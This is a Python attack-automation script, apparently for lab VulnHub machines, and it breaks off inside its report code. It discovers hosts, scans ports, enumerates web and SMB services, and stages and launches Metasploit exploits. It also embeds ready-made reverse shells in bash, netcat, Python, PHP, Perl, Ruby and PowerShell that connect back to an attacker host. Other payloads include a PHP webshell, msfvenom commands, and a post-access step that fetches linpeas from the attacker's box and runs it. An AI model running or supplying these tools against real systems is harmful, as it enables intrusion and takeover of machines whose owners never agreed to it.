#!/usr/bin/env python3
"""
VulnHub Attack & Report Script v3
=================================

An end-to-end attack workflow for an *authorized* VulnHub-style VM, built to get
you from "I don't even know the IP" to a shell as fast as possible.

    Phase 0 - Discover   : find the target VM on your local network.
    Phase 1 - Scan       : full-port sweep, then service/version + NSE + CVE.
    Phase 2 - Enumerate  : deep per-service recon. Heavy on web (the usual way
                           into a VulnHub box): page/title/CMS fingerprint, quick
                           path checks, dir brute, nikto, whatweb, plus
                           searchsploit on every detected version.
    Phase 3 - Exploit    : map findings to known exploits (catalog + searchsploit
                           + vulners), stage Metasploit modules in exploit.rc,
                           and really exploit SMB null sessions.
    Phase 4 - Access     : ready-to-paste reverse shells (prefilled with your
                           LHOST/LPORT), a listener command, shell-stabilization,
                           and post-access priv-esc + flag-hunting commands.

Tools are used when present and *printed as commands* when not, so the script is
useful even on a stock box with only nmap + Python. Everything is collected into
an HTML report and a shells.txt.

Authorized use only. Run this only against machines you own or have written
permission to test (your class lab / your own VulnHub VM). It asks for YES.
"""
from __future__ import annotations

import argparse
import json
import os
import re
import shlex
import shutil
import socket
import ssl
import subprocess
import sys
import time
import urllib.error
import urllib.request
import xml.etree.ElementTree as ET
from dataclasses import dataclass, field, asdict
from datetime import datetime
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

HERE = Path(__file__).resolve().parent
VULN_DB_PATH = HERE / "vuln_db.json"

# Two-stage scan: a fast sweep of all 65535 ports, then a detailed scan of the
# ones found open. --ports overrides stage 1.
NSE_SCRIPTS = ("banner,vulners,http-title,http-headers,http-methods,http-enum,"
               "http-robots.txt,ftp-anon,smb-os-discovery,smb-enum-shares,"
               "mysql-info,ssl-cert")

# Candidate wordlists for directory brute-forcing (first one that exists wins).
WORDLISTS = (
    "/usr/share/seclists/Discovery/Web-Content/common.txt",
    "/usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt",
    "/usr/share/wordlists/dirb/common.txt",
    "/usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt",
)

# Quick paths worth checking on any web server (cheap wins before a full brute).
WEB_PATHS = (
    "/robots.txt", "/.git/HEAD", "/.htaccess", "/server-status", "/phpinfo.php",
    "/admin/", "/administrator/", "/login", "/login.php", "/wp-login.php",
    "/phpmyadmin/", "/adminer.php", "/backup/", "/backups/", "/uploads/",
    "/upload.php", "/config.php", "/.env", "/README.md", "/university/",
    "/cms/", "/portal/", "/dashboard/", "/test/", "/dev/", "/api/",
)

# CMS / tech fingerprints: regex on the homepage -> label used for searchsploit.
WEB_SIGNATURES = {
    "WordPress": r"wp-content|wp-includes|wp-login",
    "Joomla": r"joomla|com_content|/media/system/js",
    "Drupal": r"drupal|sites/default/files|misc/drupal.js",
    "eFront": r"efront",
    "Moodle": r"moodle",
    "phpMyAdmin": r"phpmyadmin",
    "Apache Tomcat": r"apache tomcat|/manager/html",
    "Jenkins": r"jenkins|x-jenkins",
    "Magento": r"magento|/skin/frontend",
    "Webmin": r"webmin",
}

# Reverse-shell payloads. {lhost}/{lport} are filled at runtime. These are
# standard, widely published one-liners for use on your own authorized target.
REV_SHELLS = (
    ("bash tcp", "bash -i >& /dev/tcp/{lhost}/{lport} 0>&1"),
    ("bash 196", "0<&196;exec 196<>/dev/tcp/{lhost}/{lport};sh <&196 >&196 2>&196"),
    ("nc mkfifo", "rm -f /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc {lhost} {lport} >/tmp/f"),
    ("nc -e", "nc {lhost} {lport} -e /bin/sh"),
    ("python3", "python3 -c 'import socket,subprocess,os;s=socket.socket();s.connect((\"{lhost}\",{lport}));[os.dup2(s.fileno(),f) for f in(0,1,2)];import pty;pty.spawn(\"/bin/bash\")'"),
    ("php", "php -r '$s=fsockopen(\"{lhost}\",{lport});exec(\"/bin/sh -i <&3 >&3 2>&3\");'"),
    ("perl", "perl -e 'use Socket;$i=\"{lhost}\";$p={lport};socket(S,PF_INET,SOCK_STREAM,getprotobyname(\"tcp\"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,\">&S\");open(STDOUT,\">&S\");open(STDERR,\">&S\");exec(\"/bin/sh -i\");}'"),
    ("ruby", "ruby -rsocket -e'f=TCPSocket.open(\"{lhost}\",{lport}).to_i;exec sprintf(\"/bin/sh -i <&%d >&%d 2>&%d\",f,f,f)'"),
    ("powershell", "powershell -nop -c \"$c=New-Object Net.Sockets.TCPClient('{lhost}',{lport});$s=$c.GetStream();[byte[]]$b=0..65535|%{{0}};while(($i=$s.Read($b,0,$b.Length)) -ne 0){{$d=(New-Object Text.ASCIIEncoding).GetString($b,0,$i);$r=(iex $d 2>&1|Out-String);$s.Write(([Text.Encoding]::ASCII).GetBytes($r),0,$r.Length)}}\""),
)

# Commands to run once you have a shell (post-access).
POST_ACCESS = (
    "id; whoami; hostname; uname -a; cat /etc/os-release",
    "sudo -l",
    "find / -perm -4000 -type f 2>/dev/null          # SUID binaries",
    "find / -writable -type d 2>/dev/null | head",
    "cat /etc/passwd; ls -la /home /root 2>/dev/null",
    "find / \\( -iname '*flag*' -o -iname 'user.txt' -o -iname 'root.txt' -o -iname 'local.txt' \\) 2>/dev/null",
    "crontab -l; cat /etc/crontab 2>/dev/null",
    "# serve+run linpeas from your box:  python3 -m http.server 8000",
    "wget http://{lhost}:8000/linpeas.sh -O /tmp/lp.sh && chmod +x /tmp/lp.sh && /tmp/lp.sh",
)


# ---------------------------------------------------------------------------
# Data model
# ---------------------------------------------------------------------------

@dataclass
class Service:
    port: int
    proto: str
    name: str
    product: str
    version: str
    extrainfo: str
    scripts: Dict[str, str] = field(default_factory=dict)

    def banner(self) -> str:
        return " ".join(p for p in (self.product, self.version, self.extrainfo) if p)


@dataclass
class Finding:
    port: int
    service: str
    name: str
    severity: str
    action: str                       # msf | smb | connect | probe | note
    banner: str = ""
    command: str = ""
    module: Optional[str] = None
    payload: Optional[str] = None
    opts: Dict[str, str] = field(default_factory=dict)
    client: Optional[List[str]] = None
    env: Dict[str, str] = field(default_factory=dict)
    detail: str = ""


@dataclass
class Step:
    """One enumeration action: a command we ran, or would run if the tool
    were installed. Recorded for the report."""
    phase: str
    label: str
    command: str
    output: str = ""
    ran: bool = False


# ---------------------------------------------------------------------------
# Helpers
# ---------------------------------------------------------------------------

def now_ts() -> str:
    return time.strftime("%Y%m%d-%H%M%S", time.localtime())


def have(binary: str) -> bool:
    return shutil.which(binary) is not None


def load_vuln_db(path: Path = VULN_DB_PATH) -> Dict[str, Any]:
    """Load the vulnerability catalog. The engine carries no vuln data of its
    own; a different catalog file retargets catalog-based matching."""
    with open(path, encoding="utf-8") as f:
        return json.load(f)


def run(cmd: List[str], *, timeout_s: int, dry_run: bool) -> Tuple[int, str, str]:
    rendered = " ".join(shlex.quote(c) for c in cmd)
    if dry_run:
        return 0, f"[DRY-RUN] {rendered}\n", ""
    try:
        p = subprocess.run(cmd, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                           text=True, timeout=timeout_s, check=False)
        return p.returncode, p.stdout, p.stderr
    except subprocess.TimeoutExpired:
        return 124, "", f"[TIMEOUT] {rendered}"
    except FileNotFoundError as e:
        return 127, "", str(e)


def run_step(phase: str, label: str, argv: List[str], *, timeout_s: int,
             dry_run: bool, max_out: int = 6000) -> Step:
    """Run a command if its tool exists, else record it as a command to run."""
    rendered = " ".join(shlex.quote(c) for c in argv)
    if not have(argv[0]):
        return Step(phase, label, rendered, output=f"[{argv[0]} not installed - run manually]", ran=False)
    rc, out, err = run(argv, timeout_s=timeout_s, dry_run=dry_run)
    body = (out or "") + (("\n[stderr] " + err) if err.strip() else "")
    body = body.strip()
    if len(body) > max_out:
        body = body[:max_out] + f"\n... (truncated, {len(body)} bytes total)"
    return Step(phase, label, rendered, output=body or "(no output)", ran=not dry_run)


def fill(template: str, **kw: Any) -> str:
    try:
        return template.format(**kw)
    except (KeyError, IndexError, ValueError):
        return template


def detect_lhost(target: str = "8.8.8.8") -> str:
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.connect((target, 9))
            return s.getsockname()[0]
    except OSError:
        return "127.0.0.1"


def check_env() -> int:
    """Report what's installed, so you can confirm the box before the exam."""
    print("VulnHub Attack & Report - environment check")
    print("=" * 50)
    print(f"Python      : {sys.version.split()[0]}  ({sys.executable})")
    print(f"Platform    : {sys.platform}")
    print(f"Catalog     : {'found' if VULN_DB_PATH.exists() else 'MISSING'}  ({VULN_DB_PATH.name})")
    groups = {
        "required": ["nmap"],
        "net/shell": ["nc", "ncat", "curl", "wget"],
        "web": ["gobuster", "ffuf", "feroxbuster", "nikto", "whatweb"],
        "exploit": ["searchsploit", "msfconsole", "sqlmap", "hydra"],
        "smb/ftp": ["smbclient", "smbmap", "enum4linux", "enum4linux-ng", "ftp"],
        "db clients": ["mysql", "psql"],
    }
    for group, tools in groups.items():
        marks = [f"{t} {'OK' if have(t) else '--'}" for t in tools]
        print(f"  {group:<11}: " + "   ".join(marks))
    wl = next((w for w in WORDLISTS if Path(w).exists()), None)
    print(f"  wordlist   : {wl or 'none found (install seclists or use --wordlist)'}")
    print()
    if not have("nmap"):
        print("[!] nmap is REQUIRED and missing:  sudo dnf install -y nmap")
        return 1
    missing = [t for g in ("net/shell", "web", "exploit", "smb/ftp")
               for t in groups[g] if not have(t)]
    if missing:
        print("[i] Optional tools missing (the script prints their commands instead):")
        print("    " + ", ".join(missing))
    print("[OK] nmap present - the core workflow will run. Python is only stdlib, no pip needed.")
    return 0


def guess_cidr(lhost: str) -> str:
    """Best-effort /24 for the local subnet (good enough for a lab network)."""
    parts = lhost.split(".")
    if len(parts) == 4:
        return ".".join(parts[:3]) + ".0/24"
    return "192.168.1.0/24"


# ---------------------------------------------------------------------------
# PHASE 0 - discover the target
# ---------------------------------------------------------------------------

def discovery_help(lhost: str, cidr: str) -> str:
    return (
        f"Your IP looks like {lhost} (subnet ~ {cidr}).\n"
        "Find the VM with any of:\n"
        f"  sudo arp-scan --localnet\n"
        f"  sudo netdiscover -r {cidr}\n"
        f"  nmap -sn {cidr}\n"
        "The VM is usually the host that isn't your laptop or the gateway (.1/.2/.254)."
    )


def discover_hosts(cidr: str, *, timeout_s: int, dry_run: bool) -> List[str]:
    """Ping-sweep the subnet with nmap and return the hosts that are up."""
    out_xml = Path(f"discover-{now_ts()}.xml")
    cmd = ["nmap", "-sn", "-n", "-oX", str(out_xml), cidr]
    rc, out, err = run(cmd, timeout_s=timeout_s, dry_run=dry_run)
    if dry_run:
        print(out)
        return []
    hosts: List[str] = []
    try:
        root = ET.parse(out_xml).getroot()
        for host in root.findall("host"):
            st = host.find("status")
            addr = host.find("address")
            if st is not None and st.get("state") == "up" and addr is not None:
                hosts.append(addr.get("addr", ""))
    except (ET.ParseError, OSError):
        pass
    finally:
        out_xml.unlink(missing_ok=True)
    return [h for h in hosts if h]


# ---------------------------------------------------------------------------
# PHASE 1 - scan
# ---------------------------------------------------------------------------

def nmap_quick_ports(target: str, out_xml: Path, *, timeout_s: int,
                     dry_run: bool) -> Tuple[List[int], str]:
    """Fast sweep of all 65535 ports; return the open ones."""
    cmd = ["nmap", "-Pn", "-n", "-T4", "--min-rate", "1500", "-p-",
           "-oX", str(out_xml), target]
    rc, out, err = run(cmd, timeout_s=timeout_s, dry_run=dry_run)
    if dry_run:
        return [], out
    ports: List[int] = []
    try:
        root = ET.parse(out_xml).getroot()
        for p in root.findall(".//port"):
            st = p.find("state")
            if st is not None and st.get("state") == "open":
                ports.append(int(p.get("portid", "0")))
    except (ET.ParseError, OSError):
        pass
    return sorted(set(ports)), out


def nmap_detail(target: str, out_xml: Path, *, ports: str, nse: str,
                timeout_s: int, dry_run: bool) -> Tuple[int, str, str]:
    cmd = ["nmap", "-Pn", "-n", "-T4", "--open", "--reason",
           "-sV", "-sC", "--version-intensity", "5",
           "-p", ports, "--script", nse, "-oX", str(out_xml), target]
    return run(cmd, timeout_s=timeout_s, dry_run=dry_run)


def parse_services(xml_path: Path) -> List[Service]:
    services: List[Service] = []
    if not xml_path.exists():
        return services
    try:
        root = ET.parse(xml_path).getroot()
    except ET.ParseError:
        return services
    for host in root.findall("host"):
        for port in host.findall("./ports/port"):
            state = port.find("state")
            if state is None or state.get("state") != "open":
                continue
            svc = port.find("service")
            scripts = {s.get("id", ""): (s.get("output", "") or "")
                       for s in port.findall("script")}
            services.append(Service(
                port=int(port.get("portid", "0")),
                proto=port.get("protocol", "tcp"),
                name=(svc.get("name") if svc is not None else "") or "",
                product=(svc.get("product") if svc is not None else "") or "",
                version=(svc.get("version") if svc is not None else "") or "",
                extrainfo=(svc.get("extrainfo") if svc is not None else "") or "",
                scripts=scripts,
            ))
    return services


def match_findings(services: List[Service], db: Dict[str, Any]) -> List[Finding]:
    findings: List[Finding] = []
    for svc in services:
        entry = db.get(str(svc.port))
        if not entry:
            continue
        hay = f"{svc.name} {svc.banner()}".lower().strip()
        for spec in entry.get("findings", []):
            pat = spec.get("match", "")
            if pat and not re.search(pat, hay, re.IGNORECASE):
                continue
            findings.append(Finding(
                port=svc.port, service=entry.get("service", svc.name),
                name=spec.get("name", ""), severity=spec.get("severity", "Info"),
                action=spec.get("action", "note"),
                banner=svc.banner() or svc.name,
                command=spec.get("command", ""),
                module=spec.get("module") or None,
                payload=spec.get("payload") or None,
                opts=dict(spec.get("opts", {})),
                client=list(spec["client"]) if spec.get("client") else None,
                env=dict(spec.get("env", {})),
            ))
    return findings


def cve_findings(services: List[Service]) -> List[Finding]:
    out: List[Finding] = []
    for svc in services:
        raw = svc.scripts.get("vulners", "")
        if not raw.strip():
            continue
        best: Dict[str, float] = {}
        for cve, score in re.findall(r"(CVE-\d{4}-\d+)\s+(\d+\.\d+)", raw):
            s = float(score)
            if cve not in best or s > best[cve]:
                best[cve] = s
        for cve in re.findall(r"CVE-\d{4}-\d+", raw):
            best.setdefault(cve, 0.0)
        if not best:
            continue
        ranked = sorted(best.items(), key=lambda kv: kv[1], reverse=True)
        top = ranked[0][1]
        sev = "High" if top >= 7 else "Medium" if top >= 4 else "Low"
        shown = ranked[:12]
        listing = "\n".join(
            f"  {c}  CVSS {s if s else '?'}  https://vulners.com/cve/{c}"
            for c, s in shown)
        if len(ranked) > len(shown):
            listing += f"\n  ... and {len(ranked) - len(shown)} more"
        out.append(Finding(
            port=svc.port, service=svc.name or "service",
            name=f"Known CVEs for {svc.banner() or svc.name} ({len(ranked)})",
            severity=sev, action="note", banner=svc.banner() or svc.name,
            command=f"nmap -sV --script vulners -p{svc.port} <target>\n{listing}"))
    return out


# ---------------------------------------------------------------------------
# PHASE 2 - enumerate (web-heavy)
# ---------------------------------------------------------------------------

def http_get(url: str, timeout: float = 6.0) -> Tuple[int, Dict[str, str], str]:
    """Fetch a URL with the stdlib (no curl needed). Returns status, headers, body."""
    ctx = ssl.create_default_context()
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    req = urllib.request.Request(url, headers={"User-Agent": "Mozilla/5.0 (lab-scan)"})
    try:
        with urllib.request.urlopen(req, timeout=timeout, context=ctx) as r:
            body = r.read(200_000).decode("latin-1", "replace")
            return r.status, {k.lower(): v for k, v in r.headers.items()}, body
    except urllib.error.HTTPError as e:
        return e.code, {k.lower(): v for k, v in (e.headers or {}).items()}, ""
    except Exception:
        return 0, {}, ""


def web_fingerprint(target: str, svc: Service) -> Tuple[List[Step], List[Finding]]:
    """Stdlib web recon: homepage title/server/CMS, forms, and quick path checks.
    Works with zero external tools."""
    scheme = "https" if ("ssl" in svc.name or svc.port in (443, 8443)) else "http"
    base = f"{scheme}://{target}:{svc.port}"
    steps: List[Step] = []
    findings: List[Finding] = []

    status, headers, body = http_get(base + "/")
    nmap_web = " ".join(svc.scripts.get(k, "") for k in
                        ("http-title", "http-server-header", "http-enum", "http-generator"))
    title = ""
    m = re.search(r"<title[^>]*>(.*?)</title>", body, re.IGNORECASE | re.DOTALL)
    if m:
        title = re.sub(r"\s+", " ", m.group(1)).strip()[:120]
    elif svc.scripts.get("http-title"):
        title = svc.scripts["http-title"].strip()[:120]
    server = headers.get("server", "")
    powered = headers.get("x-powered-by", "")
    has_form = bool(re.search(r"<form", body, re.IGNORECASE))
    has_pw = bool(re.search(r'type=["\']?password', body, re.IGNORECASE))
    summary = (f"GET {base}/ -> {status}\n"
               f"  Server: {server or '?'}   X-Powered-By: {powered or '?'}\n"
               f"  Title: {title or '?'}\n"
               f"  Form: {'yes' if has_form else 'no'}   "
               f"password field: {'yes' if has_pw else 'no'}")
    steps.append(Step("Phase 2 - web", f"Fingerprint {base}/",
                      f"curl -sSi {base}/", output=summary, ran=True))

    # CMS / tech detection -> searchsploit target (body + headers + nmap scripts)
    blob = (body + " " + server + " " + powered + " " + nmap_web + " " + title).lower()
    for label, pat in WEB_SIGNATURES.items():
        if re.search(pat, blob, re.IGNORECASE):
            findings.append(Finding(
                port=svc.port, service="http",
                name=f"Web tech detected: {label}",
                severity="Medium", action="note", banner=title or base,
                command=f"searchsploit {label.lower()}\nwhatweb {base}/"))

    if has_pw:
        findings.append(Finding(
            port=svc.port, service="http", name="Login form present",
            severity="Medium", action="note", banner=title or base,
            command=(f"# Try default creds, then test the login/params for SQLi:\n"
                     f"sqlmap -u '{base}/login.php' --forms --batch --dbs")))

    # Quick path checks (cheap wins before a full dir brute). Skip entirely if
    # the homepage didn't respond, so we don't hammer a dead/filtered port.
    hits = []
    if status:
        for path in WEB_PATHS:
            st, _, _ = http_get(base + path, timeout=3.0)
            if st and st < 400:
                hits.append(f"  {st}  {base}{path}")
    if hits:
        steps.append(Step("Phase 2 - web", f"Interesting paths on {base}",
                          "for p in <WEB_PATHS>; do curl -o/dev/null -sw '%{http_code} %{url_effective}\\n' $p; done",
                          output="\n".join(hits), ran=True))
        findings.append(Finding(
            port=svc.port, service="http",
            name=f"Reachable paths ({len(hits)})", severity="Low",
            action="note", banner=base,
            command="\n".join(h.strip() for h in hits)))
    return steps, findings


def web_tools(target: str, svc: Service, *, wordlist: Optional[str],
              timeout_s: int, dry_run: bool) -> List[Step]:
    """Run external web tools if present, else record their commands."""
    scheme = "https" if ("ssl" in svc.name or svc.port in (443, 8443)) else "http"
    base = f"{scheme}://{target}:{svc.port}"
    steps: List[Step] = []

    if have("whatweb"):
        steps.append(run_step("Phase 2 - web", f"whatweb {base}",
                              ["whatweb", "-a", "3", base + "/"],
                              timeout_s=min(timeout_s, 60), dry_run=dry_run))

    wl = wordlist or next((w for w in WORDLISTS if Path(w).exists()), None)
    if have("gobuster"):
        if wl:
            steps.append(run_step("Phase 2 - web", f"gobuster dir {base}",
                                  ["gobuster", "dir", "-u", base + "/", "-w", wl,
                                   "-t", "40", "-q", "--no-error"],
                                  timeout_s=min(timeout_s, 300), dry_run=dry_run))
        else:
            steps.append(Step("Phase 2 - web", "gobuster dir",
                              f"gobuster dir -u {base}/ -w <wordlist> -t 40 -q",
                              output="[no wordlist found - install seclists or pass --wordlist]"))
    elif have("ffuf") and wl:
        steps.append(run_step("Phase 2 - web", f"ffuf {base}",
                              ["ffuf", "-u", base + "/FUZZ", "-w", wl,
                               "-mc", "200,204,301,302,307,401,403", "-s"],
                              timeout_s=min(timeout_s, 300), dry_run=dry_run))
    else:
        steps.append(Step("Phase 2 - web", "directory brute-force",
                          f"gobuster dir -u {base}/ -w {wl or '<wordlist>'} -t 40 -q",
                          output="[gobuster/ffuf not installed - run manually]"))

    if have("nikto"):
        steps.append(run_step("Phase 2 - web", f"nikto {base}",
                              ["nikto", "-h", base + "/", "-maxtime", "120s"],
                              timeout_s=min(timeout_s, 180), dry_run=dry_run))
    else:
        steps.append(Step("Phase 2 - web", "nikto",
                          f"nikto -h {base}/ -maxtime 120s",
                          output="[nikto not installed - run manually]"))
    return steps


def searchsploit_findings(services: List[Service], *, timeout_s: int,
                          dry_run: bool) -> Tuple[List[Step], List[Finding]]:
    """Run searchsploit against every detected product+version."""
    steps: List[Step] = []
    findings: List[Finding] = []
    seen: set = set()
    for svc in services:
        terms = " ".join(x for x in (svc.product, svc.version) if x).strip()
        if not terms or terms in seen:
            continue
        seen.add(terms)
        if have("searchsploit"):
            st = run_step("Phase 2 - exploits", f"searchsploit {terms}",
                          ["searchsploit", "--color=false"] + terms.split(),
                          timeout_s=min(timeout_s, 60), dry_run=dry_run)
            steps.append(st)
            if st.ran and "Exploits: No Results" not in st.output and st.output and "not installed" not in st.output:
                hit_lines = [l for l in st.output.splitlines()
                             if "|" in l and "---" not in l][:10]
                if hit_lines:
                    findings.append(Finding(
                        port=svc.port, service=svc.name or "service",
                        name=f"Public exploits for {terms}", severity="High",
                        action="note", banner=svc.banner(),
                        command="searchsploit " + terms + "\n" + "\n".join(hit_lines)))
        else:
            steps.append(Step("Phase 2 - exploits", f"searchsploit {terms}",
                              f"searchsploit {terms}",
                              output="[searchsploit not installed - run manually]"))
    return steps, findings


def enum_ftp(target: str, svc: Service, *, timeout_s: int, dry_run: bool) -> List[Step]:
    return [run_step("Phase 2 - ftp", f"FTP anonymous check (port {svc.port})",
                     ["nmap", "-p", str(svc.port), "--script", "ftp-anon", target],
                     timeout_s=min(timeout_s, 60), dry_run=dry_run)]


def enum_smb(target: str, *, timeout_s: int, dry_run: bool) -> List[Step]:
    steps = []
    if have("enum4linux-ng"):
        steps.append(run_step("Phase 2 - smb", "enum4linux-ng",
                              ["enum4linux-ng", "-A", target],
                              timeout_s=min(timeout_s, 180), dry_run=dry_run))
    elif have("enum4linux"):
        steps.append(run_step("Phase 2 - smb", "enum4linux",
                              ["enum4linux", "-a", target],
                              timeout_s=min(timeout_s, 180), dry_run=dry_run))
    tool = "smbmap" if have("smbmap") else "smbclient"
    argv = (["smbmap", "-H", target, "-u", "", "-p", ""] if tool == "smbmap"
            else ["smbclient", "-L", f"//{target}", "-N"])
    steps.append(run_step("Phase 2 - smb", "SMB shares (null session)", argv,
                          timeout_s=min(timeout_s, 90), dry_run=dry_run))
    return steps


# ---------------------------------------------------------------------------
# PHASE 3 - exploit (catalog + SMB + msf staging)  [kept from v2]
# ---------------------------------------------------------------------------

def tcp_probe(target: str, port: int, timeout: float = 4.0) -> str:
    try:
        with socket.create_connection((target, port), timeout=timeout) as s:
            s.settimeout(timeout)
            try:
                data = s.recv(256)
            except socket.timeout:
                data = b""
        banner = data.decode("latin-1", "replace").strip()
        return f"TCP connect OK{(' - banner: ' + banner) if banner else ''}"
    except OSError as e:
        return f"TCP connect failed: {e}"


def smb_null(target: str, *, timeout_s: int, dry_run: bool) -> str:
    tool = "smbmap" if have("smbmap") else ("smbclient" if have("smbclient") else None)
    if tool is None:
        return f"smbmap/smbclient not installed - run: smbclient -L //{target} -N"
    cmd = (["smbmap", "-H", target, "-u", "", "-p", ""] if tool == "smbmap"
           else ["smbclient", "-L", f"//{target}", "-N"])
    rc, out, err = run(cmd, timeout_s=min(timeout_s, 90), dry_run=dry_run)
    body = (out or "").strip() or (err or "").strip() or "(no output)"
    return f"$ {' '.join(shlex.quote(c) for c in cmd)}\n{body}"


def msf_lines(target: str, f: Finding, lhost: str) -> List[str]:
    lines = ["setg AutoVerifySession false", f"use {f.module}", f"set RHOSTS {target}"]
    for k, v in f.opts.items():
        lines.append(f"set {k} {v}")
    if f.payload:
        lines.append(f"set PAYLOAD {f.payload}")
        if "reverse" in f.payload:
            lines.append(f"set LHOST {lhost}")
    return lines


def build_exploit_rc(target: str, findings: List[Finding], lhost: str) -> str:
    out = ["# exploit.rc - generated by msf_attack.py",
           "# Run with:  msfconsole -q -r exploit.rc",
           f"# Target: {target}   LHOST (auto): {lhost}", ""]
    staged = 0
    for f in findings:
        if f.action != "msf" or not f.module:
            continue
        staged += 1
        out.append(f"# [{f.severity}] {f.name} (port {f.port})")
        out.extend(msf_lines(target, f, lhost))
        out.append("exploit -z")
        out.append("")
    if staged == 0:
        out.append("# (no msf-exploitable finding)")
    return "\n".join(out) + "\n"


def stage_exploits(target: str, findings: List[Finding], *, lhost: str,
                   timeout_s: int, dry_run: bool) -> str:
    for f in findings:
        if f.action == "smb":
            f.detail = smb_null(target, timeout_s=timeout_s, dry_run=dry_run)
        elif f.action == "msf":
            probe = tcp_probe(target, f.port) if not dry_run else "[DRY-RUN] probe"
            f.detail = f"{probe}\n-> staged in exploit.rc (module {f.module})"
        else:
            f.detail = f.command
    return build_exploit_rc(target, findings, lhost)


def connect_spec(target: str, f: Finding, lhost: str
                 ) -> Optional[Tuple[str, Optional[List[str]], Dict[str, str]]]:
    if f.action == "connect" and f.client:
        argv = [fill(a, target=target, lhost=lhost, port=f.port, user="user") for a in f.client]
        return (f"{f.name} (port {f.port})", argv, dict(f.env))
    if f.action == "smb":
        if have("smbclient"):
            return (f"SMB null session -> smbclient (port {f.port})",
                    ["smbclient", "-L", f"//{target}", "-N"], {})
        return (f"SMB null session (port {f.port})", None, {})
    if f.action == "msf" and f.module:
        if have("msfconsole"):
            setup = "; ".join(msf_lines(target, f, lhost) + ["run"])
            return (f"Metasploit {f.module} -> type 'run'",
                    ["msfconsole", "-q", "-x", setup], {})
        return (f"Metasploit {f.module}", None, {})
    return None


def launch(argv: Optional[List[str]], env_extra: Dict[str, str], *, msf_rc: Optional[Path]) -> None:
    if argv is None:
        if msf_rc and have("msfconsole"):
            cmd = ["msfconsole", "-q", "-r", str(msf_rc)]
            print(f"[+] {' '.join(shlex.quote(a) for a in cmd)}")
            subprocess.run(cmd)
        else:
            print(f"[i] msfconsole not installed. Run: msfconsole -q -r {msf_rc or 'exploit.rc'}")
        return
    if not have(argv[0]):
        print(f"[absent] client '{argv[0]}' not installed. Command:")
        print("    " + " ".join(shlex.quote(a) for a in argv))
        return
    env = os.environ.copy()
    env.update(env_extra)
    print(f"[+] {' '.join(shlex.quote(a) for a in argv)}  (Ctrl-D / exit to return)")
    try:
        subprocess.run(argv, env=env)
    except KeyboardInterrupt:
        print()


def run_phase3_menu(target: str, findings: List[Finding], *, msf_rc: Optional[Path], lhost: str) -> None:
    options = [(f, spec) for f in findings if (spec := connect_spec(target, f, lhost))]
    if not options:
        print("[CONNECT] No finding offers a direct connection. Use the reverse shells in the report.")
        return
    while True:
        print(f"\n=== CONNECT ({target}) ===")
        for i, (f, (label, argv, _)) in enumerate(options, 1):
            tag = "msf" if argv is None else ("ok" if have(argv[0]) else "missing client")
            print(f"  {i}. [{tag:>14}] {label}")
        print("  0. Quit")
        choice = input("Choice: ").strip()
        if choice in ("0", "q", ""):
            return
        if not choice.isdigit() or not (1 <= int(choice) <= len(options)):
            print("Invalid option.")
            continue
        _, (_, argv, env) = options[int(choice) - 1]
        launch(argv, env, msf_rc=msf_rc)


def _priority(f: Finding) -> int:
    if f.port == 1524:
        return -1
    return {"connect": 0, "smb": 1, "msf": 2}.get(f.action, 5)


def run_phase3_auto(target: str, findings: List[Finding], *, msf_rc: Optional[Path], lhost: str) -> bool:
    options = [(f, spec) for f in findings if (spec := connect_spec(target, f, lhost))]
    options.sort(key=lambda it: (_priority(it[0]), it[0].port))
    if not options:
        print("[AUTO] Nothing connectable automatically. Use the reverse shells in the report.")
        return False
    print(f"\n=== AUTO CONNECT ({target}) ===")
    for f, (label, argv, env) in options:
        runnable = argv is not None and have(argv[0])
        status = "ready" if runnable else ("msf" if argv is None else "client missing")
        print(f"  [{status:>14}] {label}")
        if runnable:
            print(f"\n[+] Opening: {label}\n")
            launch(argv, env, msf_rc=msf_rc)
            print("\n[i] Session closed.")
            return True
    print("\n[-] No ready client. Use the reverse shells / menu.")
    return False


# ---------------------------------------------------------------------------
# PHASE 4 - access: reverse shells + post-access
# ---------------------------------------------------------------------------

def gen_payloads(lhost: str, lport: int) -> str:
    lines = [f"# Reverse shells - attacker: {lhost}:{lport}",
             f"# 1) Start a listener on YOUR box:",
             f"     nc -lvnp {lport}       # or: rlwrap nc -lvnp {lport}   / pwncat-cs -lp {lport}",
             "",
             "# 2) Run ONE of these on the TARGET (paste into RCE / webshell / upload):"]
    for name, tpl in REV_SHELLS:
        lines.append(f"\n## {name}")
        lines.append(fill(tpl, lhost=lhost, lport=lport))
    lines += [
        "",
        "## URL-encoded bash (handy for a ?cmd= webshell)",
        f"bash%20-c%20'bash%20-i%20%3E%26%20/dev/tcp/{lhost}/{lport}%200%3E%261'",
        "",
        "## PHP webshell to upload (then browse to it):",
        "<?php system($_GET['c']); ?>        # usage: shell.php?c=id",
        "",
        "## msfvenom payloads",
        f"msfvenom -p php/reverse_php LHOST={lhost} LPORT={lport} -f raw -o shell.php",
        f"msfvenom -p linux/x64/shell_reverse_tcp LHOST={lhost} LPORT={lport} -f elf -o shell.elf",
        f"msfvenom -p windows/x64/shell_reverse_tcp LHOST={lhost} LPORT={lport} -f exe -o shell.exe",
        "",
        "## Stabilise the shell once you land it:",
        "python3 -c 'import pty;pty.spawn(\"/bin/bash\")'   # then Ctrl-Z",
        "stty raw -echo; fg                                 # then: export TERM=xterm",
    ]
    return "\n".join(lines) + "\n"


def post_access_text(lhost: str) -> str:
    return "\n".join(fill(c, lhost=lhost) for c in POST_ACCESS)


# ---------------------------------------------------------------------------
# Report
# ---------------------------------------------------------------------------

def esc(text: str) -> str:
    return (text.replace("&", "&amp;").replace("<", "&lt;").replace(">", "&gt;")
            .replace('"', "&quot;").replace("'", "&#x27;"))


SEV_RANK = {"High": 0, "Medium": 1, "Low": 2, "Info": 3}
SEV_COLOR = {"High": "#ff5252", "Medium": "#ffb74d", "Low": "#4fc3f7", "Info": "#9e9e9e"}


def severity_summary(findings: List[Finding]) -> str:
    counts: Dict[str, int] = {}
    for f in findings:
        counts[f.severity] = counts.get(f.severity, 0) + 1
    parts = [f"{s}: {counts[s]}" for s in ("High", "Medium", "Low", "Info") if counts.get(s)]
    return "  ".join(parts) or "none"


